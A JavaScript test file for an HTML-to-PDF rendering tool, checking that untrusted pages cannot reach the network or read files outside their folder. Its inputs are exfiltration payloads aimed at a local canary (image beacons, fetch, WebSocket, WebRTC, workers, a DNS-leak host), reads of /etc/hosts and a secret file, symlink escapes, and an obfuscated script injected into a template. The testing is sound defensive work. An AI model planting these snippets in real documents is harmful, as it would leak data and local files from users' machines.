// The pages of a package are not trusted (Part 3 §2.3, rule P2): nothing of them leaves the machine while a document is rendered or checked,
// and nothing outside the folder of the document is read. Every way out is tried against a local canary that must receive nothing:
// no connection, no request, no datagram.
import { test, describe, before, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import dgram from 'node:dgram';
import { spawn, execFileSync } from 'node:child_process';
import { pathToFileURL } from 'node:url';
import { renderPdf, renderSeries, availableEngines, findChrome, gotenbergFiles } from '../src/pdf.js';
import { build } from '../src/build.js';
import { check, hasPoppler } from '../src/check.js';
import { validatePackage } from '../src/validate.js';
import { preview } from '../src/preview.js';
import { run } from '../src/cli.js';
import { hasSpec } from './support.js';
import { mkdir, cleanup, copyExample, seal } from './pkg-helpers.js';

const chrome = !findChrome() && 'Chrome not found', poppler = hasPoppler();
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const got = [];
const server = http.createServer((q, r) => { got.push(`http ${q.method} ${q.url}`); r.end('x'); });
server.on('connection', () => got.push('tcp')); server.on('upgrade', (q, s) => { got.push('ws'); s.destroy(); });
const udp = dgram.createSocket('udp4'); udp.on('message', () => got.push('udp'));
// the canary listens on every interface: loopback, and the address of the machine (a browser treats loopback apart)
const HOSTS = ['127.0.0.1', Object.values(os.networkInterfaces()).flat().find((a) => a.family === 'IPv4' && !a.internal)?.address].filter(Boolean);
let P, U;
before(async () => { await new Promise((r) => server.listen(0, r)); P = server.address().port; await new Promise((r) => udp.bind(0, r)); U = udp.address().port; });
after(() => { server.closeAllConnections(); server.close(); udp.close(); cleanup(); });

const SECRET = 'OUTSIDEMARKER';
/** A folder `doc/` with the document, and a secret file next to it, outside. */
function folder(body) {
  const base = mkdir(), dir = path.join(base, 'doc'), secret = path.join(base, 'secret.txt');
  fs.mkdirSync(dir); fs.writeFileSync(secret, SECRET);
  const file = path.join(dir, 'doc.html');
  fs.writeFileSync(file, `<!doctype html><html><head><meta charset="utf-8"></head><body><p>KEPT</p>${body(pathToFileURL(secret).href, base)}</body></html>`);
  return { file, dir, base, secret };
}
/** Renders a document and gives what was blocked and the text of the PDF. A little time is left to late requests before the canary is read. */
async function render(body) {
  got.length = 0;
  const f = folder(body), pdf = path.join(f.dir, 'doc.pdf');
  const r = await renderPdf(f.file, pdf);
  await sleep(100);
  return { ...f, blocked: r.blocked, text: poppler ? execFileSync('pdftotext', [pdf, '-'], { encoding: 'utf8' }) : 'KEPT' };
}
/** A script that waits a little, so that what it starts has the time to leave. */
const script = (code) => `<script>window.oqfReady=false;try{${code}}catch(e){console.log(e)}setTimeout(()=>{window.oqfReady=true},500)</script>`;

// [name, body(base URL of the canary, host), type of the blocked request; null when the browser itself asks nothing]
const WAYS = [
  ['an image built by a script (the case found)', (B) => script(`new Image().src='${B}/x'`), 'Image'],
  ['a static image', (B) => `<img src="${B}/i">`, 'Image'],
  ['fetch', (B) => script(`fetch('${B}/f').catch(()=>{})`), /Fetch|XHR/],
  ['XHR', (B) => script(`const x=new XMLHttpRequest();x.open('GET','${B}/x');x.send()`), /XHR|Fetch/],
  ['WebSocket', (B) => script(`new WebSocket('${B.replace('http', 'ws')}/w')`), 'WebSocket'],
  ['sendBeacon', (B) => script(`navigator.sendBeacon('${B}/b','data')`), 'Ping'],
  ['EventSource', (B) => script(`new EventSource('${B}/e')`), /EventSource|XHR|Other/],
  ['an iframe', (B) => `<iframe src="${B}/frame"></iframe>`, 'Document'],
  ['a script in an iframe of the document', (B) => script(`const f=document.createElement('iframe');f.srcdoc='<script>fetch("${B}/s").catch(()=>{});new WebSocket("${B.replace('http', 'ws')}/sw")<\\/script>';document.body.append(f)`), /Fetch|XHR|WebSocket/],
  ['a redirection of the page', (B) => script(`location.href='${B}/nav'`), 'Document'],
  ['a meta refresh', (B) => `<meta http-equiv="refresh" content="0;url=${B}/refresh"><script>window.oqfReady=false;setTimeout(()=>{window.oqfReady=true},500)</script>`, 'Document'],
  ['window.open', (B) => script(`window.open('${B}/open')`), 'Window'],
  ['a form that is sent', (B) => `<form id="f" method="post" action="${B}/form"><input name="a" value="secret"></form>${script('document.getElementById("f").submit()')}`, 'Document'],
  ['a link with ping, clicked', (B) => `<a id="a" href="${B}/clicked" ping="${B}/ping">x</a>${script('document.getElementById("a").click()')}`, 'Document'],
  ['preload and prefetch', (B) => `<link rel="preload" as="image" href="${B}/preload"><link rel="prefetch" href="${B}/prefetch">${script('')}`, /Other|Image|Fetch/],
  ['preconnect and dns-prefetch', (B) => `<link rel="preconnect" href="${B}"><link rel="dns-prefetch" href="//canary.example">${script('')}`, 'Preconnect'],
  ['a name to resolve', () => script(`fetch('http://leak-data.canary.example/x').catch(()=>{})`), /Fetch|XHR/],
  ['a style sheet, @import and url()', (B) => `<link rel="stylesheet" href="${B}/l.css"><style>@import url("${B}/i.css"); body{background:url("${B}/bg.png")}</style>`, 'Stylesheet'],
  ['a font', (B) => `<style>@font-face{font-family:x;src:url("${B}/font.woff2")} p{font-family:x}</style>`, 'Font'],
  ['WebRTC with a STUN server', (B, H) => script(`const c=new RTCPeerConnection({iceServers:[{urls:'stun:${H}:${U}'}]});c.createDataChannel('a');c.createOffer().then(o=>c.setLocalDescription(o))`), 'WebRTC'],
  ['WebRTC taken from a new frame', (B, H) => script(`const f=document.createElement('iframe');document.body.append(f);const C=f.contentWindow.RTCPeerConnection;const c=new C({iceServers:[{urls:'stun:${H}:${U}'}]});c.createDataChannel('a');c.createOffer().then(o=>c.setLocalDescription(o))`), 'WebRTC'],
  ['WebTransport', (B, H) => script(`new WebTransport('https://${H}:${U}/t')`), null],
  ['a worker', (B) => script(`new Worker(URL.createObjectURL(new Blob(["fetch('${B}/worker').catch(()=>{});new WebSocket('${B.replace('http', 'ws')}/ww')"])))`), /Fetch|XHR|WebSocket/],
  ['a shared worker', (B) => script(`new SharedWorker(URL.createObjectURL(new Blob(["fetch('${B}/shared').catch(()=>{})"])))`), null],
];

describe('no way out of the page reaches the network', { skip: chrome, concurrency: 1 }, () => {
  for (const [name, body, type] of WAYS) test(name, async () => {
    for (const H of HOSTS) {
      const r = await render(() => body(`http://${H}:${P}`, H));
      assert.deepEqual(got, [], `${H}: the canary received ${got.join(', ')}`);
      if (type) assert.ok(r.blocked.some((b) => (type.test ? type.test(b.type) : b.type === type)), `${H}: not reported, blocked = ${JSON.stringify(r.blocked)}`);
      assert.match(r.text, /KEPT/, 'the document is still printed');
    }
  });
});

describe('nothing outside the folder of the document is read', { skip: chrome, concurrency: 1 }, () => {
  const reads = {
    'an image': (url) => `<img src="${url}">`,
    'an iframe': (url) => `<iframe src="${url}"></iframe>`,
    'an iframe of /etc/hosts': () => '<iframe src="file:///etc/hosts" width="500" height="400"></iframe>',
    'a relative path that leaves the folder': () => '<iframe src="../secret.txt"></iframe>',
    'an object and an embed': (url) => `<object data="${url}"></object><embed src="${url}">`,
    'fetch and XHR': (url) => `<div id="d"></div>${script(`const x=new XMLHttpRequest();x.open('GET','${url}',false);x.send();document.getElementById('d').textContent=x.responseText`)}`,
    'a style sheet and a font': (url) => `<link rel="stylesheet" href="${url}"><style>@font-face{font-family:x;src:url("${url}")} p{font-family:x}</style>`,
    'a script': (url) => `<script src="${url}"></script>`,
    'a redirection of the page': (url) => script(`location.href='${url}'`),
    'window.open': (url) => script(`window.open('${url}')`),
    'a data: frame that names a local file': (url) => `<iframe src="data:text/html,<iframe src='${url}'></iframe><img src='${url}'>"></iframe>`,
  };
  for (const [name, body] of Object.entries(reads)) test(name, async () => {
    const r = await render(body);
    assert.doesNotMatch(r.text, new RegExp(`${SECRET}|localhost|broadcasthost`), 'no content of the file in the PDF');
    assert.match(r.text, /KEPT/);
    if (name !== 'a data: frame that names a local file') assert.ok(r.blocked.length, 'reported');
  });
  test('a symbolic link of the folder that leaves it', async () => {
    const f = folder(() => '<iframe src="link.txt" width="500"></iframe>'), pdf = path.join(f.dir, 'doc.pdf');
    fs.symlinkSync(f.secret, path.join(f.dir, 'link.txt'));
    const r = await renderPdf(f.file, pdf);
    assert.equal(r.blocked.length, 1);
    if (poppler) assert.doesNotMatch(execFileSync('pdftotext', [pdf, '-'], { encoding: 'utf8' }), new RegExp(SECRET));
  });
  test('the files of the folder, data: and blob: are loaded as before', async () => {
    const f = folder(() => `<link rel="stylesheet" href="s.css"><p><iframe src="in.txt" width="500"></iframe></p><img id="i" src="data:image/gif;base64,R0lGODlhAQABAAAAACw="><img src="a%20b/c.svg">${script("const i=new Image();i.src=URL.createObjectURL(new Blob(['<svg xmlns=\"http://www.w3.org/2000/svg\"/>'],{type:'image/svg+xml'}));document.body.append(i)")}`);
    fs.writeFileSync(path.join(f.dir, 's.css'), 'p::after{content:"STYLED"}'); fs.writeFileSync(path.join(f.dir, 'in.txt'), 'INSIDE');
    fs.mkdirSync(path.join(f.dir, 'a b')); fs.writeFileSync(path.join(f.dir, 'a b/c.svg'), '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"/>');
    const pdf = path.join(f.dir, 'doc.pdf'), r = await renderPdf(f.file, pdf);
    assert.deepEqual(r.blocked, []);
    if (poppler) { const t = execFileSync('pdftotext', [pdf, '-'], { encoding: 'utf8' }); assert.match(t, /STYLED/); assert.match(t, /INSIDE/); }
  });
});

describe('the result of pdf, check and validate say it', { skip: chrome || (!hasSpec && 'spec examples not found'), concurrency: 1 }, () => {
  /** A copy of the example whose price list holds the script of the finding: the address is assembled, so that no text of the source names it. */
  const hostile = () => {
    const pkg = copyExample('roller-shutter'), f = path.join(pkg, 'print/models/price-list/main.liquid');
    fs.writeFileSync(f, fs.readFileSync(f, 'utf8').replace('{% block body %}', `{% block body %}<script>new Image().src=['ht','tp://127.0.0.1:${P}/x'].join('')</script>`));
    return seal(pkg);
  };
  test('pdf gives the list, renderSeries too, and the command line ends with code 2', async () => {
    got.length = 0;
    const out = mkdir(), b = await build({ package: hostile(), model: 'price-list', out });
    const r = await renderSeries(b.parts.map((p) => ({ id: p.id, html: p.file })), path.join(out, 'a.pdf'));
    assert.match(r.blocked[0].url, /127\.0\.0\.1:\d+\/x$/);
    const lines = [];
    assert.equal(await run(['pdf', b.file, '--out', path.join(out, 'b.pdf')], (l) => lines.push(l)), 2);
    assert.ok(lines.some((l) => /^P2 .*127\.0\.0\.1/.test(l)), lines.join('\n'));
    assert.deepEqual(got, []);
  });
  test('check fails with rule P2', async () => {
    got.length = 0;
    const pkg = hostile(), b = await build({ package: pkg, model: 'price-list', out: mkdir() });
    const r = await check({ package: pkg, html: b.file });
    assert.equal(r.ok, false); assert.equal(r.report.resources.blocked[0].rule, 'P2');
    assert.ok(r.report.resources.remote.some((u) => /127\.0\.0\.1:\d+\/x$/.test(u)), 'the address is listed in resources.remote (§2.3)');
    assert.deepEqual(got, []);
  });
  test('validate reports rule P2', async () => {
    got.length = 0;
    const r = await validatePackage(hostile(), { model: 'price-list' });
    assert.ok(r.rules.includes('P2'), JSON.stringify(r.violations));
    assert.deepEqual(got, []);
  });
});

describe('Gotenberg gets no script (its network cannot be cut from here)', () => {
  /** A false Gotenberg that keeps what it is sent. */
  let fake, url, sent = [];
  before(async () => {
    fake = http.createServer(async (q, r) => { let body = ''; for await (const c of q) body += c; sent.push(body); r.writeHead(500); r.end('no'); });
    await new Promise((r) => fake.listen(0, '127.0.0.1', r)); url = `http://127.0.0.1:${fake.address().port}`;
  });
  after(() => { fake.closeAllConnections(); fake.close(); });
  const refused = {
    'a script element': '<script>1</script>', 'an on… attribute': '<img src="data:," onerror="x()">', 'an on… attribute after a slash': '<svg/onload=x()>',
    'an iframe': '<iframe src="file:///etc/hosts"></iframe>', 'a meta refresh': '<meta http-equiv="refresh" content="0;url=http://x.example">',
    'a remote image without quotes': '<img src=http://x.example/a.png>', 'an address written with entities': '<img src="&#102;ile:///etc/hosts">',
    'a path that leaves the folder': '<img src="../secret.png">', 'a preconnection': '<link rel="preconnect" href="//x.example">', 'a url() outside': '<style>p{background:url(file:///etc/hosts)}</style>',
  };
  for (const [name, html] of Object.entries(refused)) test(`refused: ${name}`, async () => {
    sent = [];
    const f = folder(() => html);
    await assert.rejects(renderPdf(f.file, path.join(f.dir, 'a.pdf'), { engine: 'gotenberg', gotenberg: url }), (e) => e.rule === 'P2' && /chrome engine/.test(e.message));
    assert.equal(sent.length, 0, 'nothing was sent');
  });
  test('a document without script is sent with a policy that forbids scripts and connections; a hyperlink is no resource', async () => {
    sent = [];
    const f = folder(() => '<a href="https://example.org/configure">online</a>');
    await assert.rejects(renderPdf(f.file, path.join(f.dir, 'a.pdf'), { engine: 'gotenberg', gotenberg: url }), /Gotenberg 500/);
    assert.match(sent[0], /<!doctype html><meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'none'; connect-src 'none'/);
  });
  test('no file outside the folder travels with the document', () => {
    const f = folder(() => '<style>p{background:url(../secret.txt)} div{background:url(link.txt)}</style>');
    fs.symlinkSync(f.secret, path.join(f.dir, 'link.txt'));
    assert.deepEqual(gotenbergFiles(f.file).map((x) => x.name), ['index.html']);
  });
  const real = process.env.GOTENBERG_URL;
  test('a real Gotenberg prints the files of the folder under the policy', { skip: (!real || !poppler) && 'set GOTENBERG_URL' }, async () => {
    if (!(await availableEngines({ gotenberg: real })).gotenberg) return;
    const f = folder(() => '<link rel="stylesheet" href="s.css"><style>img{width:30px;height:30px}</style><img src="images/a.svg">'), pdf = path.join(f.dir, 'a.pdf');
    fs.mkdirSync(path.join(f.dir, 'images')); fs.writeFileSync(path.join(f.dir, 'images/a.svg'), '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><text y="8" font-size="8">IMG</text></svg>');
    fs.writeFileSync(f.file, fs.readFileSync(f.file, 'utf8').replace('<p>KEPT</p>', '<style>p::after{content:" STYLED"}</style><p>KEPT</p>'));
    await renderPdf(f.file, pdf, { engine: 'gotenberg', gotenberg: real });
    assert.match(execFileSync('pdftotext', [pdf, '-'], { encoding: 'utf8' }), /KEPT STYLED/);
    assert.ok(execFileSync('pdfimages', ['-list', pdf], { encoding: 'utf8' }) !== null);
  });
});

describe('the preview runs no script of the text it is given', { skip: chrome }, () => {
  test('neither an onerror nor a remote image leaves the page', async () => {
    got.length = 0;
    const B = `http://127.0.0.1:${P}`;
    const srv = await preview({ package: path.join(path.dirname(new URL(import.meta.url).pathname), '../../../spec/examples/roller-shutter'), port: 0, text: `<img src="x" onerror="new Image().src='${B}/onerror'"><img src="${B}/remote"><meta http-equiv="refresh" content="0;url=${B}/refresh"><link rel="preconnect" href="${B}">` });
    const profile = mkdir();
    const proc = spawn(findChrome(), ['--headless=new', '--disable-gpu', '--no-first-run', `--user-data-dir=${profile}`, '--remote-debugging-port=0', `http://127.0.0.1:${srv.address().port}/`], { stdio: 'ignore' });
    await sleep(4000);
    proc.kill(); await new Promise((r) => proc.once('exit', r));
    srv.closeAllConnections(); srv.close();
    assert.deepEqual(got, [], got.join(', '));
  });
});
